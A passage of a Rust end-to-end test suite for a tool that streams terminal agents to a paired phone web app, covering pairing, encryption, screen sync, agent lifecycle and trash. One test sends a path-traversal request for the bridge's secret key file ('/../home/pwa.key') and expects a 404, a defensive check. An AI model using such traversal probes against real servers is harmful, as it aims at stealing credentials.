use std::io::{Read, Write};
use std::net::TcpStream;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::Mutex;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use tungstenite::protocol::frame::coding::CloseCode;
use tungstenite::{Message, WebSocket};

use orkai::client;
use orkai::config::Config;
use orkai::launch::Launcher;
use orkai::model::{AgentId, AgentKind, AgentState, LaunchSpec, NewAgent};
use orkai::paths::Home;
use orkai::project;
use orkai::protocol::{ClientMsg, HolderMsg, TermSize};
use orkai::pwa::crypto::{self, Channel, Ephemeral, Secret, Side};
use orkai::pwa::hub::{Event, Hub};
use orkai::pwa::protocol::{
    AgentView, BridgeMsg, Details, Greeting, Overview, PhoneMsg, Push, Screen, StartRequest, Tone, VERSION,
};
use orkai::pwa::push;
use orkai::pwa::server::{OUTDATED, Outbox, Peer, REPLACED, Server, UNPAIRED};
use orkai::routines::{Draft, Missed, RunResult, Schedule};
use orkai::store::Store;
use orkai::trash::{Item, ItemKind};

const TIMEOUT: Duration = Duration::from_secs(25);
const HOST: &str = "testhost";
static COUNTER: AtomicU64 = AtomicU64::new(0);

struct Fixture {
    dir: PathBuf,
    secret: Secret,
    port: u16,
    store: Store,
    hub: Arc<Hub>,
}

impl Drop for Fixture {
    fn drop(&mut self) {
        for record in self.store.list_agents().unwrap_or_default() {
            if let Ok(Some(runtime)) = self.store.read_runtime(record.id) {
                let _ = client::deliver(&runtime, &ClientMsg::Kill);
            }
        }
        std::thread::sleep(Duration::from_millis(500));
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

fn fixture() -> Fixture {
    let dir = std::env::temp_dir().join(format!(
        "orkai-pwa-e2e-{}-{}-{}",
        std::process::id(),
        orkai::util::now_ms(),
        COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    let store = Store::open(Home::at(dir.join("home"))).unwrap();
    let launcher = Launcher::new(store.clone(), Config::default(), Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    let hub = Hub::new(launcher, HOST.to_string());
    let secret = crypto::secret().unwrap();
    let server = Server::bind(0, Arc::clone(&hub), secret).unwrap();
    let port = server.port();
    std::thread::spawn(move || server.serve());
    Fixture { dir, secret, port, store, hub }
}

#[test]
fn a_paired_phone_reports_its_device_to_the_desktop() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.send(&PhoneMsg::Device {
        model: Some("Pixel 8".into()),
        os_version: Some("14".into()),
        standalone: true,
        client: Some("tab-1".into()),
        push: None,
    });
    let deadline = Instant::now() + TIMEOUT;
    while fx.hub.devices().first().and_then(|device| device.model.as_deref()) != Some("Pixel 8")
        && Instant::now() < deadline
    {
        std::thread::sleep(Duration::from_millis(10));
    }
    let device = fx.hub.devices().pop().expect("the paired phone is listed");
    assert_eq!(device.model.as_deref(), Some("Pixel 8"));
    assert_eq!(device.os_version.as_deref(), Some("14"));
    assert!(device.standalone);
    assert!(device.since_ms > 0);
}

#[test]
fn a_phone_app_that_allows_notifications_is_kept_for_the_alerts_until_it_turns_them_off() {
    let fx = fixture();
    let home = fx.store.home().clone();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let device = |push: Option<Option<Push>>| PhoneMsg::Device {
        model: Some("Pixel 8".into()),
        os_version: Some("14".into()),
        standalone: true,
        client: Some("app-1".into()),
        push,
    };
    let kept = |want: usize| {
        let deadline = Instant::now() + TIMEOUT;
        while push::phones(&home).len() != want && Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(10));
        }
        push::phones(&home)
    };
    phone.send(&device(Some(Some(Push { token: "ExponentPushToken[abc]".into(), device: "d1".into() }))));
    let phones = kept(1);
    assert_eq!(phones.len(), 1);
    assert_eq!(
        (phones[0].client.as_str(), phones[0].token.as_str(), phones[0].device.as_str()),
        ("app-1", "ExponentPushToken[abc]", "d1")
    );
    phone.send(&device(None));
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(push::phones(&home).len(), 1, "a phone that does not know yet keeps what it said before");
    phone.send(&device(Some(None)));
    assert!(kept(0).is_empty(), "a phone that turned notifications off is forgotten");
}

#[test]
fn a_tab_replaced_by_another_tab_of_the_same_browser_is_told_so_and_the_new_one_stays() {
    let fx = fixture();
    let tab = |model: &str| PhoneMsg::Device {
        model: Some(model.into()),
        os_version: None,
        standalone: false,
        client: Some("tab-1".into()),
        push: None,
    };
    let listed = |model: &str| {
        let deadline = Instant::now() + TIMEOUT;
        while fx.hub.devices().iter().all(|device| device.model.as_deref() != Some(model)) && Instant::now() < deadline
        {
            std::thread::sleep(Duration::from_millis(10));
        }
    };
    let mut first = Phone::pair(fx.port, &fx.secret);
    first.send(&tab("first"));
    listed("first");
    let mut second = Phone::pair(fx.port, &fx.secret);
    second.send(&tab("second"));
    listed("second");
    assert_eq!(close_code(&mut first.ws), Some(REPLACED), "the old tab learns why it was closed");
    assert_eq!(fx.hub.phones(), 1);
    second.send(&PhoneMsg::Sync);
    second.until(|message| matches!(message, BridgeMsg::State(_)).then_some(()));
    let models: Vec<_> = fx.hub.devices().into_iter().filter_map(|device| device.model).collect();
    assert_eq!(models, ["second"]);
}

#[test]
fn a_server_without_a_window_serves_its_agents_on_loopback_until_whoever_started_it_goes_away() {
    use std::io::BufRead;
    use std::process::{Command, Stdio};

    let dir = std::env::temp_dir().join(format!(
        "orkai-serve-e2e-{}-{}-{}",
        std::process::id(),
        orkai::util::now_ms(),
        COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    let mut server = Command::new(env!("CARGO_BIN_EXE_orkai"))
        .args(["__serve", "--port", "0"])
        .env(orkai::paths::HOME_ENV, dir.join("home"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    let mut line = String::new();
    std::io::BufReader::new(server.stdout.take().unwrap()).read_line(&mut line).unwrap();
    let (port, secret) = orkai::pwa::serve::parse_ready(&line).expect("the server says where it listens and its key");
    let mut phone = Phone::pair(port, &secret);
    phone.until(|message| matches!(message, BridgeMsg::Welcome { .. }).then_some(()));
    let overview = phone.overview_where(|_| true);
    assert!(overview.sessions.iter().any(|session| session.name == "default"));

    let taken = Command::new(env!("CARGO_BIN_EXE_orkai"))
        .args(["__serve", "--port", &port.to_string()])
        .env(orkai::paths::HOME_ENV, dir.join("home"))
        .stdin(Stdio::null())
        .stderr(Stdio::null())
        .output()
        .unwrap();
    assert!(!taken.status.success());
    assert_eq!(String::from_utf8_lossy(&taken.stdout).trim(), "octo-error port", "a taken port is said in one line");

    drop(server.stdin.take());
    let deadline = Instant::now() + TIMEOUT;
    while server.try_wait().unwrap().is_none() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(20));
    }
    let ended = server.try_wait().unwrap();
    let _ = server.kill();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(ended.is_some_and(|status| status.success()), "the server leaves when its input closes");
}

#[test]
fn the_public_serve_command_keeps_running_without_input_and_never_prints_the_key() {
    use std::process::{Command, Stdio};

    let dir = std::env::temp_dir().join(format!(
        "orkai-keep-e2e-{}-{}-{}",
        std::process::id(),
        orkai::util::now_ms(),
        COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    let port = std::net::TcpListener::bind(("127.0.0.1", 0)).unwrap().local_addr().unwrap().port();
    let mut server = Command::new(env!("CARGO_BIN_EXE_orkai"))
        .args(["serve", "--port", &port.to_string()])
        .env(orkai::paths::HOME_ENV, dir.join("home"))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    let deadline = Instant::now() + TIMEOUT;
    while TcpStream::connect(("127.0.0.1", port)).is_err() && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(20));
    }
    let secret = orkai::pwa::bridge::load_secret(&Home::at(dir.join("home"))).unwrap();
    let mut phone = Phone::pair(port, &secret);
    phone.until(|message| matches!(message, BridgeMsg::Welcome { .. }).then_some(()));
    std::thread::sleep(Duration::from_millis(300));
    let alive = server.try_wait().unwrap().is_none();
    let _ = server.kill();
    let mut printed = String::new();
    let _ = server.stdout.take().unwrap().read_to_string(&mut printed);
    let _ = server.wait();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(alive, "the server stays up when its input is closed");
    assert!(printed.is_empty(), "nothing is printed, so a service log never holds the key: {printed}");
}

#[test]
fn the_public_serve_command_says_on_stderr_which_port_it_listens_on_and_prints_no_key() {
    use std::io::BufRead;
    use std::process::{Command, Stdio};

    let dir = std::env::temp_dir().join(format!(
        "orkai-listen-e2e-{}-{}-{}",
        std::process::id(),
        orkai::util::now_ms(),
        COUNTER.fetch_add(1, Ordering::Relaxed)
    ));
    let mut server = Command::new(env!("CARGO_BIN_EXE_orkai"))
        .args(["serve", "--port", "0"])
        .env(orkai::paths::HOME_ENV, dir.join("home"))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let mut line = String::new();
    std::io::BufReader::new(server.stderr.take().unwrap()).read_line(&mut line).unwrap();
    let port: u16 = line.trim().rsplit(' ').next().unwrap().parse().expect("the line ends with the port");
    let reachable = TcpStream::connect(("127.0.0.1", port)).is_ok();
    let secret = orkai::pwa::bridge::load_secret(&Home::at(dir.join("home"))).unwrap();
    let _ = server.kill();
    let mut printed = String::new();
    let _ = server.stdout.take().unwrap().read_to_string(&mut printed);
    let _ = server.wait();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(reachable, "the port in the line is the one the server listens on");
    assert!(!line.contains(&orkai::pwa::crypto::encode(&secret)), "the key is never printed: {line}");
    assert!(printed.is_empty(), "stdout stays empty: {printed}");
}

fn socket(port: u16) -> WebSocket<TcpStream> {
    let stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
    stream.set_read_timeout(Some(TIMEOUT)).unwrap();
    tungstenite::client(format!("ws://127.0.0.1:{port}/ws"), stream).unwrap().0
}

fn hello(ws: &mut WebSocket<TcpStream>, version: u32) -> Ephemeral {
    let own = Ephemeral::generate().unwrap();
    let key = crypto::encode(own.public_key());
    ws.send(Message::text(serde_json::to_string(&Greeting::Hello { version, key }).unwrap())).unwrap();
    own
}

fn close_code(ws: &mut WebSocket<TcpStream>) -> Option<u16> {
    loop {
        match ws.read() {
            Ok(Message::Close(frame)) => return frame.map(|frame| u16::from(frame.code)),
            Ok(_) => {}
            Err(_) => return None,
        }
    }
}

struct Phone {
    ws: WebSocket<TcpStream>,
    channel: Channel,
    text: Vec<String>,
}

impl Phone {
    fn pair(port: u16, secret: &Secret) -> Self {
        let mut ws = socket(port);
        let own = hello(&mut ws, VERSION);
        let Message::Text(reply) = ws.read().unwrap() else { panic!("expected the hello of the bridge") };
        let Greeting::Hello { version, key } = serde_json::from_str(reply.as_str()).unwrap() else {
            panic!("the bridge refused the hello")
        };
        assert_eq!(version, VERSION);
        let peer = crypto::decode_public_key(&key).unwrap();
        let channel = Channel::establish(Side::Phone, own, &peer, secret).unwrap();
        let mut phone = Phone { ws, channel, text: Vec::new() };
        phone.send(&PhoneMsg::Sync);
        phone
    }

    fn send(&mut self, message: &PhoneMsg) {
        let frame = self.channel.seal(&serde_json::to_vec(message).unwrap()).unwrap();
        self.ws.send(Message::binary(frame)).unwrap();
    }

    fn read(&mut self) -> BridgeMsg {
        loop {
            match self.ws.read().expect("the bridge closed the connection") {
                Message::Binary(frame) => {
                    let plain = self.channel.open(&frame).expect("a frame from the bridge did not decrypt");
                    return serde_json::from_slice(&plain).unwrap();
                }
                Message::Ping(_) | Message::Pong(_) => {}
                other => panic!("unexpected message {other:?}"),
            }
        }
    }

    fn until<T>(&mut self, mut wanted: impl FnMut(BridgeMsg) -> Option<T>) -> T {
        let deadline = Instant::now() + TIMEOUT;
        while Instant::now() < deadline {
            if let Some(found) = wanted(self.read()) {
                return found;
            }
        }
        panic!("the message did not arrive in time");
    }

    fn overview_where(&mut self, check: impl Fn(&Overview) -> bool) -> Overview {
        self.until(|message| match message {
            BridgeMsg::State(overview) if check(&overview) => Some(overview),
            _ => None,
        })
    }

    fn screen_where(&mut self, check: impl Fn(&Screen, &str) -> bool) -> Screen {
        let mut text = std::mem::take(&mut self.text);
        let found = self.until(|message| match message {
            BridgeMsg::Screen(screen) => {
                if screen.full || text.len() != usize::from(screen.rows) {
                    text = vec![String::new(); usize::from(screen.rows)];
                }
                for (row, runs) in &screen.lines {
                    if let Some(line) = text.get_mut(usize::from(*row)) {
                        *line = runs.iter().map(|run| run.0.as_str()).collect();
                    }
                }
                check(&screen, &text.join("\n")).then_some(screen)
            }
            _ => None,
        });
        self.text = text;
        found
    }
}

fn agent(overview: &Overview, id: AgentId) -> Option<&AgentView> {
    overview.agents.iter().find(|agent| agent.id == id)
}

fn running(agent: &AgentView) -> bool {
    !agent.starting && matches!(agent.state, AgentState::Idle | AgentState::Working | AgentState::Done)
}

fn add_agent(store: &Store, name: &str, cwd: PathBuf) -> AgentId {
    let draft =
        NewAgent { session: "default".into(), name: name.into(), kind: AgentKind::Terminal, cwd, task: String::new() };
    store.create_agent(draft).unwrap().id
}

fn start_terminal(fx: &Fixture, name: &str) -> AgentId {
    let (program, args) = if cfg!(windows) {
        (PathBuf::from("cmd.exe"), vec!["/q".to_string()])
    } else {
        (PathBuf::from("/bin/sh"), Vec::new())
    };
    start_program(fx, name, program, args)
}

fn start_program(fx: &Fixture, name: &str, program: PathBuf, args: Vec<String>) -> AgentId {
    let cwd = fx.dir.join(name);
    std::fs::create_dir_all(&cwd).unwrap();
    let id = add_agent(&fx.store, name, cwd.clone());
    let spec = LaunchSpec {
        kind: AgentKind::Terminal,
        program,
        args,
        cwd,
        env: vec![("TERM".into(), "xterm-256color".into())],
        env_remove: Vec::new(),
        initial_input: None,
        rows: 24,
        cols: 80,
        test: None,
    };
    fx.store.write_launch(id, &spec).unwrap();
    orkai::launch::spawn_holder(fx.store.home(), id, Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    orkai::launch::wait_for_runtime(&fx.store, id, TIMEOUT).unwrap();
    id
}

fn http_get(port: u16, path: &str) -> String {
    let mut stream = TcpStream::connect(("127.0.0.1", port)).unwrap();
    stream.set_read_timeout(Some(TIMEOUT)).unwrap();
    write!(stream, "GET {path} HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n").unwrap();
    let mut response = String::new();
    stream.read_to_string(&mut response).unwrap();
    response
}

#[test]
fn the_bridge_serves_the_app_and_a_health_check() {
    let fx = fixture();
    let index = http_get(fx.port, "/");
    assert!(index.starts_with("HTTP/1.1 200 OK"), "{index}");
    assert!(index.contains("<title>Octo</title>"));
    assert!(index.contains("Content-Security-Policy: default-src 'self'"));
    assert!(http_get(fx.port, "/health").ends_with("\r\n\r\norkai"));
    assert!(http_get(fx.port, "/../home/pwa.key").starts_with("HTTP/1.1 404"));
}

#[test]
fn a_paired_phone_receives_the_workspace() {
    let fx = fixture();
    let id = add_agent(&fx.store, "worker", fx.dir.clone());
    let mut phone = Phone::pair(fx.port, &fx.secret);
    let BridgeMsg::Welcome { host, .. } = phone.read() else { panic!("the bridge did not welcome the phone") };
    assert_eq!(host, HOST);
    let overview = phone.overview_where(|overview| !overview.agents.is_empty());
    assert_eq!(overview.host, HOST);
    assert!(overview.kinds.contains(&AgentKind::Terminal));
    assert_eq!(overview.sessions.iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), ["default"]);
    let worker = agent(&overview, id).unwrap();
    assert_eq!(worker.name, "worker");
    assert!(worker.starting, "a fresh record that is not running yet is starting");
    assert!(overview.now > 0);
}

#[test]
fn a_phone_without_the_secret_is_turned_away() {
    let fx = fixture();
    let mut phone_ws = socket(fx.port);
    let own = hello(&mut phone_ws, VERSION);
    let Message::Text(reply) = phone_ws.read().unwrap() else { panic!("expected the hello") };
    let Greeting::Hello { key, .. } = serde_json::from_str(reply.as_str()).unwrap() else { panic!() };
    let wrong = crypto::secret().unwrap();
    let mut channel = Channel::establish(Side::Phone, own, &crypto::decode_public_key(&key).unwrap(), &wrong).unwrap();
    let frame = channel.seal(br#"{"type":"sync"}"#).unwrap();
    phone_ws.send(Message::binary(frame)).unwrap();
    assert_eq!(close_code(&mut phone_ws), Some(UNPAIRED));
}

#[test]
fn an_outdated_phone_is_asked_to_reload() {
    let fx = fixture();
    let mut ws = socket(fx.port);
    hello(&mut ws, VERSION - 1);
    assert_eq!(close_code(&mut ws), Some(OUTDATED));
    assert_eq!(CloseCode::from(OUTDATED), CloseCode::Library(OUTDATED));
}

#[test]
fn a_tampered_frame_ends_the_session() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.read();
    let mut frame = phone.channel.seal(br#"{"type":"sync"}"#).unwrap();
    frame[0] ^= 0xff;
    phone.ws.send(Message::binary(frame)).unwrap();
    let deadline = Instant::now() + TIMEOUT;
    let closed = loop {
        match phone.ws.read() {
            Ok(Message::Close(_)) | Err(_) => break true,
            Ok(_) if Instant::now() < deadline => {}
            Ok(_) => break false,
        }
    };
    assert!(closed, "the bridge kept a session whose frames do not authenticate");
}

#[test]
fn the_phone_watches_an_agent_and_types_into_it() {
    let fx = fixture();
    let id = start_terminal(&fx, "shell");
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 60 });
    phone.screen_where(|screen, _| screen.full && screen.agent == id);
    phone.send(&PhoneMsg::Send { text: "echo orkai-pwa-$((40+2))".into() });
    let marker = if cfg!(windows) { "orkai-pwa-$((40+2))" } else { "orkai-pwa-42" };
    phone.screen_where(|_, text| text.lines().any(|line| line.trim() == marker));
}

#[test]
fn the_phone_lists_the_agent_typed_into_last_first() {
    let fx = fixture();
    let older = start_terminal(&fx, "older");
    let newer = start_terminal(&fx, "newer");
    let order = |overview: &Overview| overview.agents.iter().map(|agent| agent.id).collect::<Vec<_>>();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| overview.agents.iter().all(running) && order(overview) == [newer, older]);
    phone.send(&PhoneMsg::Open { agent: older, rows: 30, cols: 60 });
    phone.screen_where(|screen, _| screen.full && screen.agent == older);
    phone.send(&PhoneMsg::Keys { data: "x".into() });
    phone.overview_where(|overview| order(overview) == [older, newer]);
}

const FULL_SCREEN_PS1: &str = r#"
Add-Type -Namespace Orkai -Name Console -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr GetStdHandle(int handle);
[DllImport("kernel32.dll")] public static extern bool SetConsoleMode(IntPtr handle, int mode);
'@
[void][Orkai.Console]::SetConsoleMode([Orkai.Console]::GetStdHandle(-10), 0x200)
[void][Orkai.Console]::SetConsoleMode([Orkai.Console]::GetStdHandle(-11), 0x7)
$e = [char]27
[Console]::Write("$e[?1049h$e[?1002h$e[?1006hwheel-ready`r`n")
while ($true) { [Console]::Write(([string][char][Console]::In.Read()).Replace("$e", "`r`nESC")) }
"#;

const FULL_SCREEN_SH: &str = r#"
stty raw -echo
printf '\033[?1049h\033[?1002h\033[?1006hwheel-ready\r\n'
esc=$(printf '\033')
while :; do
  c=$(dd bs=1 count=1 2>/dev/null)
  if [ "$c" = "$esc" ]; then printf '\r\nESC'; else printf '%s' "$c"; fi
done
"#;

fn full_screen_echo(dir: &Path) -> (PathBuf, Vec<String>) {
    if cfg!(windows) {
        let script = dir.join("full-screen.ps1");
        std::fs::write(&script, FULL_SCREEN_PS1).unwrap();
        let args = ["-NoLogo", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File"].map(String::from);
        (PathBuf::from("powershell.exe"), [args.to_vec(), vec![script.to_string_lossy().into_owned()]].concat())
    } else {
        (PathBuf::from("/bin/sh"), vec!["-c".to_string(), FULL_SCREEN_SH.to_string()])
    }
}

#[test]
fn the_phone_scrolls_a_full_screen_agent_with_the_mouse_wheel() {
    let fx = fixture();
    let (program, args) = full_screen_echo(&fx.dir);
    let id = start_program(&fx, "full-screen", program, args);
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 50 });
    phone.screen_where(|screen, text| (screen.rows, screen.cols) == (30, 50) && text.contains("wheel-ready"));
    phone.send(&PhoneMsg::Scroll { lines: 6 });
    let up = phone.screen_where(|_, text| text.matches("ESC[<64;26;16M").count() == 2);
    assert_eq!(up.scroll, 0, "the agent scrolls itself; the phone keeps showing it live");
    phone.send(&PhoneMsg::Scroll { lines: -3 });
    phone.screen_where(|_, text| text.contains("ESC[<65;26;16M"));
}

#[test]
fn a_phone_alone_on_an_agent_gets_a_screen_its_size() {
    let fx = fixture();
    let id = start_terminal(&fx, "alone");
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 50 });
    let screen = phone.screen_where(|screen, _| (screen.rows, screen.cols) == (30, 50));
    assert_eq!(screen.agent, id);
    phone.send(&PhoneMsg::Size { rows: 26, cols: 44 });
    phone.screen_where(|screen, _| (screen.rows, screen.cols) == (26, 44));
}

#[test]
fn the_phone_gets_its_size_when_it_opens_an_agent_the_desk_shows_and_whoever_types_last_keeps_it() {
    let fx = fixture();
    let id = start_terminal(&fx, "shared");
    let runtime = fx.store.read_runtime(id).unwrap().unwrap();
    let (desk, mut reader, _) = client::connect(&runtime).unwrap();
    let desk_size = TermSize::new(40, 120);
    desk.send(&ClientMsg::Attach(desk_size)).unwrap();
    let deadline = Instant::now() + TIMEOUT;
    while Instant::now() < deadline {
        if let Ok(HolderMsg::Snapshot(snapshot)) = HolderMsg::read(&mut reader) {
            assert_eq!(snapshot.size, desk_size);
            break;
        }
    }
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 50 });
    let screen = phone.screen_where(|screen, _| screen.full);
    assert_eq!((screen.rows, screen.cols), (30, 50), "the phone must not get the screen of the desk");
    desk.send(&ClientMsg::Input(b"\r".to_vec())).unwrap();
    phone.screen_where(|screen, _| (screen.rows, screen.cols) == (40, 120));
    phone.send(&PhoneMsg::Size { rows: 30, cols: 50 });
    phone.screen_where(|screen, _| (screen.rows, screen.cols) == (30, 50));
    desk.send(&ClientMsg::Input(b"\r".to_vec())).unwrap();
    phone.screen_where(|screen, _| (screen.rows, screen.cols) == (40, 120));
    drop(desk);
    phone.screen_where(|screen, _| (screen.rows, screen.cols) == (30, 50));
}

#[test]
fn the_phone_starts_stops_and_removes_agents() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let cwd = fx.dir.join("project");
    std::fs::create_dir_all(&cwd).unwrap();
    phone.send(&PhoneMsg::Start(StartRequest {
        kind: AgentKind::Terminal,
        session: "default".into(),
        cwd: cwd.to_string_lossy().into_owned(),
        task: String::new(),
        worktree: false,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: Vec::new(),
        profile: None,
    }));
    let started = phone.overview_where(|overview| overview.agents.iter().any(running));
    let id = started.agents[0].id;
    assert_eq!(started.agents[0].name, "term-1");
    assert_eq!(started.agents[0].kind, AgentKind::Terminal);
    phone.send(&PhoneMsg::Stop { agent: id });
    phone.overview_where(|overview| agent(overview, id).is_some_and(|a| a.state == AgentState::Exited));
    phone.send(&PhoneMsg::Remove { agent: id });
    let item = trashed_item(&mut phone, "term-1");
    phone.overview_where(|overview| agent(overview, id).is_none() && overview.trash == 1);
    assert!(fx.store.load_agent(id).is_err(), "the record left the list of agents");
    assert!(fx.store.home().trashed_dir(item).is_dir(), "but its data waits in the trash");

    phone.send(&PhoneMsg::RestoreTrash { id: item });
    phone.overview_where(|overview| {
        agent(overview, id).is_some_and(|a| a.state == AgentState::Exited && a.name == "term-1") && overview.trash == 0
    });
    assert!(fx.store.load_agent(id).is_ok(), "restored as a stopped agent");

    phone.send(&PhoneMsg::Remove { agent: id });
    let item = trashed_item(&mut phone, "term-1");
    phone.send(&PhoneMsg::PurgeTrash { id: item });
    phone.overview_where(|overview| overview.trash == 0);
    wait_until("the trashed data is deleted for good", || !fx.store.home().trashed_dir(item).exists());
}

fn trashed_item(phone: &mut Phone, name: &str) -> u64 {
    phone.until(|message| match message {
        BridgeMsg::Trashed { item, name: trashed, .. } if trashed == name => Some(item),
        _ => None,
    })
}

fn trash_list(phone: &mut Phone) -> Vec<Item> {
    phone.send(&PhoneMsg::Trash);
    phone.until(|message| match message {
        BridgeMsg::Trash { items } => Some(items),
        _ => None,
    })
}

fn wait_until(what: &str, check: impl Fn() -> bool) {
    let deadline = Instant::now() + TIMEOUT;
    while !check() {
        assert!(Instant::now() < deadline, "{what}");
        std::thread::sleep(Duration::from_millis(100));
    }
}

#[test]
fn a_continuation_starts_in_the_same_folder_without_a_new_worktree_and_points_back() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let cwd = fx.dir.join("shared");
    std::fs::create_dir_all(&cwd).unwrap();
    let from = add_agent(&fx.store, "first", cwd.clone());
    let draft = NewAgent {
        session: "default".into(),
        name: "second".into(),
        kind: AgentKind::Terminal,
        cwd: cwd.clone(),
        task: String::new(),
    };
    let size = TermSize { rows: 24, cols: 80 };
    let started =
        fx.hub.launcher().create_continuing(draft, size, false, false, &fx.store.load_agent(from).unwrap()).unwrap();
    assert_eq!(started.cwd, cwd, "the folder of the first agent");
    assert!(started.worktree.is_none(), "no worktree is created for the continuation");
    assert_eq!(started.continued_from, Some(from));
    orkai::pwa::actions::mark_continued(&fx.store, from, started.id);
    assert_eq!(fx.store.load_agent(from).unwrap().continued_in, Some(started.id));
    let shown = phone.overview_where(|overview| {
        agent(overview, started.id).is_some_and(running)
            && agent(overview, from).is_some_and(|a| a.continued_in.is_some())
    });
    assert_eq!(agent(&shown, started.id).unwrap().continued_from, Some(from));
    assert_eq!(agent(&shown, from).unwrap().continued_in, Some(started.id));
    assert_eq!(agent(&shown, started.id).unwrap().cwd, cwd.to_string_lossy());
}

struct Continued {
    fx: Fixture,
    phone: Phone,
    repo: PathBuf,
    old: AgentId,
    new: AgentId,
}

fn a_terminal_continued_in_the_same_worktree() -> Continued {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let repo = fx.dir.join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    git(&repo, &["config", "user.email", "test@orkai.dev"]);
    git(&repo, &["config", "user.name", "orkai test"]);
    git(&repo, &["config", "commit.gpgsign", "false"]);
    std::fs::write(
        repo.join("readme.txt"),
        "hello
",
    )
    .unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "start"]);
    let size = TermSize { rows: 24, cols: 80 };
    let draft = |name: &str| NewAgent {
        session: "default".into(),
        name: name.into(),
        kind: AgentKind::Terminal,
        cwd: repo.clone(),
        task: String::new(),
    };
    let old = fx.hub.launcher().create(draft("old"), size, true, false, false, Default::default()).unwrap();
    let tree = old.worktree.clone().expect("the first agent has its own worktree");
    std::fs::write(
        tree.path.join("work.txt"),
        "uncommitted work
",
    )
    .unwrap();
    let mut next_draft = draft("next");
    next_draft.cwd = old.cwd.clone();
    let next = fx.hub.launcher().create_continuing(next_draft, size, false, false, &old).unwrap();
    orkai::pwa::actions::mark_continued(&fx.store, old.id, next.id);
    assert_eq!(next.worktree.as_ref().map(|w| &w.path), Some(&tree.path), "the continuation shares the worktree");
    let (old_id, next_id) = (old.id, next.id);
    phone.overview_where(|o| agent(o, old_id).is_some_and(running) && agent(o, next_id).is_some_and(running));
    Continued { fx, phone, repo, old: old_id, new: next_id }
}

fn notice_with(phone: &mut Phone, words: &[&str]) -> String {
    phone.until(|message| match message {
        BridgeMsg::Notice { text, .. } if words.iter().any(|word| text.contains(word)) => Some(text),
        _ => None,
    })
}

fn stop_and_remove(pair: &mut Continued, id: AgentId) -> u64 {
    pair.phone.send(&PhoneMsg::Stop { agent: id });
    pair.phone.overview_where(|o| agent(o, id).is_some_and(|a| a.state == AgentState::Exited));
    pair.phone.send(&PhoneMsg::Remove { agent: id });
    pair.phone.until(|message| match message {
        BridgeMsg::Trashed { item, .. } => Some(item),
        _ => None,
    })
}

fn purge(pair: &mut Continued, item: u64) {
    pair.phone.send(&PhoneMsg::PurgeTrash { id: item });
    pair.phone.overview_where(|o| o.trash == 0);
    let home = pair.fx.store.home().clone();
    wait_until("the trashed item is deleted", || !home.trashed_dir(item).exists());
}

#[test]
fn removing_the_agent_that_was_continued_keeps_the_worktree_the_continuation_still_uses() {
    let mut pair = a_terminal_continued_in_the_same_worktree();
    let tree = pair.fx.store.load_agent(pair.old).unwrap().worktree.unwrap();
    git(&tree.path, &["add", "work.txt"]);
    git(&tree.path, &["-c", "user.email=t@x", "-c", "user.name=t", "commit", "-q", "-m", "kept work"]);
    std::fs::write(
        tree.path.join("loose.txt"),
        "never committed
",
    )
    .unwrap();

    let old = pair.old;
    let old_item = stop_and_remove(&mut pair, old);
    assert!(tree.path.join("work.txt").exists() && tree.path.join("loose.txt").exists(), "the work is still there");
    assert!(git_output(&pair.repo, &["branch", "--list", &tree.branch]).contains(&tree.branch), "the branch is kept");
    assert!(pair.fx.store.load_agent(pair.old).is_err(), "the old record left the list of agents");
    pair.phone.overview_where(|o| agent(o, pair.new).is_some_and(running));

    purge(&mut pair, old_item);
    assert!(tree.path.join("loose.txt").exists(), "deleting the old one for good leaves what the continuation uses");
    assert!(git_output(&pair.repo, &["branch", "--list", &tree.branch]).contains(&tree.branch));

    let new = pair.new;
    let new_item = stop_and_remove(&mut pair, new);
    assert!(tree.path.exists(), "nothing is deleted before the item leaves the trash");
    purge(&mut pair, new_item);
